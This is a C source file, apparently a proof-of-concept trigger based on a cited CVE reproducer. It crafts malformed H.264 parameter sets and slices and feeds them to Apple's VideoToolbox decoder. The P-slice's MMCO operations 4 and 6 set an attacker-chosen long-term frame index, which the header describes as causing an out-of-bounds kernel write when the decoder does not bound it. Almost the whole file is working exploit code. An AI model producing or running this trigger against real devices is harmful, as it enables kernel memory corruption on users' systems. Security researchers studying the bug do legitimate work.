// H264Probe.c — MMCO DPB probe based on the public CVE-2026-112689 reproducer.
//
// Builds an SPS/PPS pair and a sequence of slices where the P-slice's
// dec_ref_pic_marking() uses MMCO operation 4 and operation 6 to assign a
// long_term_frame_idx chosen by the caller. When the decoder does not bound
// long_term_frame_idx against max_num_ref_frames this is an out-of-bounds
// kernel DPB write.

#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <dlfcn.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>

typedef int32_t OSStatus;
typedef struct { int64_t value; int32_t timescale; uint32_t flags; int64_t epoch; } B27CMTime;

static char g_h264_result[512];

static void put_ue(uint8_t *buf, int *bitpos, unsigned int val) {
    val += 1;
    int bits = 0;
    unsigned int tmp = val;
    while (tmp > 0) { bits++; tmp >>= 1; }
    int leading = bits - 1;
    for (int i = 0; i < leading; i++) (*bitpos)++;
    for (int i = bits - 1; i >= 0; i--) {
        int byte_index = *bitpos / 8;
        int bit_index = 7 - (*bitpos % 8);
        if ((val >> i) & 1) buf[byte_index] |= (uint8_t)(1 << bit_index);
        (*bitpos)++;
    }
}

static void put_u(uint8_t *buf, int *bitpos, unsigned int val, int n) {
    for (int i = n - 1; i >= 0; i--) {
        int byte_index = *bitpos / 8;
        int bit_index = 7 - (*bitpos % 8);
        if ((val >> i) & 1) buf[byte_index] |= (uint8_t)(1 << bit_index);
        (*bitpos)++;
    }
}

static int craft_sps(uint8_t *buf, int max_ref, int width_mbs, int height_mbs) {
    memset(buf, 0, 128);
    int bp = 0;
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 3, 2);
    put_u(buf, &bp, 7, 5);
    put_u(buf, &bp, 66, 8);
    put_u(buf, &bp, 0xC0, 8);
    put_u(buf, &bp, 31, 8);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 4);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 4);
    put_ue(buf, &bp, max_ref);
    put_u(buf, &bp, 0, 1);
    put_ue(buf, &bp, width_mbs - 1);
    put_ue(buf, &bp, height_mbs - 1);
    put_u(buf, &bp, 1, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 1, 1);
    while (bp % 8 != 0) put_u(buf, &bp, 0, 1);
    return bp / 8;
}

static int craft_pps(uint8_t *buf) {
    memset(buf, 0, 32);
    int bp = 0;
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 3, 2);
    put_u(buf, &bp, 8, 5);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 2);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, 1, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 1, 1);
    while (bp % 8 != 0) put_u(buf, &bp, 0, 1);
    return bp / 8;
}

static int craft_idr_slice(uint8_t *buf, int bufsize) {
    memset(buf, 0, bufsize);
    int bp = 0;
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 3, 2);
    put_u(buf, &bp, 5, 5);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 7);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, 0, 8);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, 0, 8);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 1);
    put_ue(buf, &bp, 25);
    while (bp % 8 != 0) put_u(buf, &bp, 0, 1);
    int pcm_bytes = 256 + 64 + 64;
    for (int i = 0; i < pcm_bytes && bp / 8 + 1 < bufsize; i++) put_u(buf, &bp, 128, 8);
    if (bp / 8 < bufsize - 1) {
        put_u(buf, &bp, 1, 1);
        while (bp % 8 != 0) put_u(buf, &bp, 0, 1);
    }
    return bp / 8;
}

static int craft_p_mmco_slice(uint8_t *buf, int bufsize, int frame_num, int poc_lsb, int lt_idx, int total_mbs) {
    memset(buf, 0, bufsize);
    int bp = 0;
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 2, 2);
    put_u(buf, &bp, 1, 5);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_u(buf, &bp, (unsigned)frame_num, 8);
    put_u(buf, &bp, (unsigned)poc_lsb, 8);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 0, 1);
    put_u(buf, &bp, 1, 1);
    put_ue(buf, &bp, 4);
    put_ue(buf, &bp, (unsigned)(lt_idx + 1));
    put_ue(buf, &bp, 6);
    put_ue(buf, &bp, (unsigned)lt_idx);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 0);
    put_ue(buf, &bp, 1);
    put_ue(buf, &bp, (unsigned)total_mbs);
    put_u(buf, &bp, 1, 1);
    while (bp % 8 != 0) put_u(buf, &bp, 0, 1);
    return bp / 8;
}

typedef OSStatus (*CreateFDFn)(void *, int, const uint8_t *[], const size_t[], int, void **);
typedef OSStatus (*CreateSessionFn)(void *, void *, void *, void *, void *, void **);
typedef void (*InvalidateFn)(void *);
typedef OSStatus (*DecodeFn)(void *, void *, uint32_t, void *, void *);
typedef void (*WaitFn)(void *);
typedef OSStatus (*CreateBBFn)(void *, size_t, uint32_t, void **);
typedef OSStatus (*AppendBBFn)(void *, const void *, size_t, void *, void *, size_t, size_t, uint32_t);
typedef OSStatus (*CreateSBFn)(void *, void *, void *, int, int, const B27CMTime *, int, const size_t *, void **);
typedef void (*ReleaseFn)(const void *);

static int submit_nal(uint8_t *slice, int slice_len, int frame_number, void *format,
                      void *session, CreateBBFn createBB, AppendBBFn appendBB,
                      CreateSBFn createSB, DecodeFn decode, ReleaseFn release) {
    size_t avcc_len = 4 + (size_t)slice_len;
    uint8_t *avcc = malloc(avcc_len);
    uint32_t network = htonl((uint32_t)slice_len);
    memcpy(avcc, &network, 4);
    memcpy(avcc + 4, slice, (size_t)slice_len);
    void *block = NULL;
    snprintf(g_h264_result, sizeof g_h264_result, "sub=createBB");
    OSStatus status = createBB(NULL, 0, 0, &block);
    snprintf(g_h264_result, sizeof g_h264_result, "sub=createBB status=%d block=%p", (int)status, block);
    if (status == 0) {
        snprintf(g_h264_result, sizeof g_h264_result, "sub=appendBB");
        status = appendBB(block, avcc, avcc_len, NULL, NULL, 0, avcc_len, 0);
        snprintf(g_h264_result, sizeof g_h264_result, "sub=appendBB status=%d", (int)status);
    }
    if (status == 0) {
        void *sample = NULL;
        size_t sample_size = avcc_len;
        B27CMTime timing[3];
        timing[0].value = 1000;
        timing[0].timescale = 30000;
        timing[0].flags = 1;
        timing[0].epoch = 0;
        timing[1].value = (int64_t)frame_number * 1000;
        timing[1].timescale = 30000;
        timing[1].flags = 1;
        timing[1].epoch = 0;
        timing[2].value = 0;
        timing[2].timescale = 30000;
        timing[2].flags = 1;
        timing[2].epoch = 0;
        snprintf(g_h264_result, sizeof g_h264_result, "sub=createSB");
        status = createSB(NULL, block, format, 1, 1, timing, 1, &sample_size, &sample);
        snprintf(g_h264_result, sizeof g_h264_result, "sub=createSB status=%d sb=%p", (int)status, sample);
        if (status == 0 && sample) {
            snprintf(g_h264_result, sizeof g_h264_result, "sub=decode");
            decode(session, sample, 0, NULL, NULL);
            snprintf(g_h264_result, sizeof g_h264_result, "sub=decode-done");
            /* keep sample alive: the asynchronous decoder may still hold references */
        }
    }
    /* keep block and avcc alive deliberately */
    snprintf(g_h264_result, sizeof g_h264_result, "sub=done");
    (void)release;
    return (int)status;
}

int b27_h264_mmco(int lt_index) {
    snprintf(g_h264_result, sizeof g_h264_result, "init");
    snprintf(g_h264_result, sizeof g_h264_result, "step=dlopen");
    void *vt = dlopen("/System/Library/Frameworks/VideoToolbox.framework/VideoToolbox", RTLD_NOW);
    void *cm = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW);
    void *cf = dlopen("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", RTLD_NOW);
    if (!vt || !cm || !cf) { snprintf(g_h264_result, sizeof g_h264_result, "dlopen failed"); return -1; }

    CreateFDFn createFD = (CreateFDFn)dlsym(cm, "CMVideoFormatDescriptionCreateFromH264ParameterSets");
    CreateSessionFn createSession = (CreateSessionFn)dlsym(vt, "VTDecompressionSessionCreate");
    InvalidateFn invalidate = (InvalidateFn)dlsym(vt, "VTDecompressionSessionInvalidate");
    DecodeFn decode = (DecodeFn)dlsym(vt, "VTDecompressionSessionDecodeFrame");
    WaitFn wait = (WaitFn)dlsym(vt, "VTDecompressionSessionWaitForAsynchronousFrames");
    CreateBBFn createBB = (CreateBBFn)dlsym(cm, "CMBlockBufferCreateEmpty");
    AppendBBFn appendBB = (AppendBBFn)dlsym(cm, "CMBlockBufferAppendMemoryBlock");
    CreateSBFn createSB = (CreateSBFn)dlsym(cm, "CMSampleBufferCreateReady");
    ReleaseFn release = (ReleaseFn)dlsym(cf, "CFRelease");
    if (!createFD || !createSession || !createBB || !appendBB || !createSB || !release) {
        snprintf(g_h264_result, sizeof g_h264_result, "missing symbols");
        return -2;
    }

    snprintf(g_h264_result, sizeof g_h264_result, "step=symbols");
    const int width_mbs = 20, height_mbs = 15, total_mbs = width_mbs * height_mbs;
    const int max_ref = 16;
    uint8_t sps[128], pps[32];
    int sps_len = craft_sps(sps, max_ref, width_mbs, height_mbs);
    int pps_len = craft_pps(pps);
    const uint8_t *params[2] = { sps, pps };
    size_t sizes[2] = { (size_t)sps_len, (size_t)pps_len };
    void *format = NULL;
    snprintf(g_h264_result, sizeof g_h264_result, "step=createFD sps=%d pps=%d", sps_len, pps_len);
    OSStatus status = createFD(NULL, 2, params, sizes, 4, &format);
    snprintf(g_h264_result, sizeof g_h264_result, "step=createFD-done status=%d fmt=%p", (int)status, format);
    if (status != 0 || !format) {
        snprintf(g_h264_result, sizeof g_h264_result, "format status=%d", (int)status);
        return -3;
    }

    void *session = NULL;
    snprintf(g_h264_result, sizeof g_h264_result, "step=createSession");
    status = createSession(NULL, format, NULL, NULL, NULL, &session);
    snprintf(g_h264_result, sizeof g_h264_result, "step=createSession-done status=%d s=%p", (int)status, session);
    if (status != 0 || !session) {
        snprintf(g_h264_result, sizeof g_h264_result, "session status=%d", (int)status);
        release(format);
        return -4;
    }

    uint8_t idr[1024];
    int idr_len = craft_idr_slice(idr, sizeof idr);
    snprintf(g_h264_result, sizeof g_h264_result, "step=submitIDR len=%d", idr_len);
    int idr_status = submit_nal(idr, idr_len, 0, format, session, createBB, appendBB, createSB, decode, release);
    snprintf(g_h264_result, sizeof g_h264_result, "step=submitIDR-done status=%d", idr_status);
    usleep(100000);

    uint8_t slice[512];
    int slice_len = craft_p_mmco_slice(slice, sizeof slice, 1, 2, lt_index, total_mbs);
    snprintf(g_h264_result, sizeof g_h264_result, "step=submitP len=%d lt=%d", slice_len, lt_index);
    int slice_status = submit_nal(slice, slice_len, 1, format, session, createBB, appendBB, createSB, decode, release);
    snprintf(g_h264_result, sizeof g_h264_result, "step=submitP-done status=%d", slice_status);
    usleep(100000);

    if (wait) wait(session);
    if (invalidate) invalidate(session);
    release(session);
    release(format);
    snprintf(g_h264_result, sizeof g_h264_result,
             "lt=%d sps=%d pps=%d idr=%d slice=%d ok", lt_index, sps_len, pps_len, idr_status, slice_status);
    return 0;
}

const char *b27_h264_mmco_text(void) {
    return g_h264_result;
}
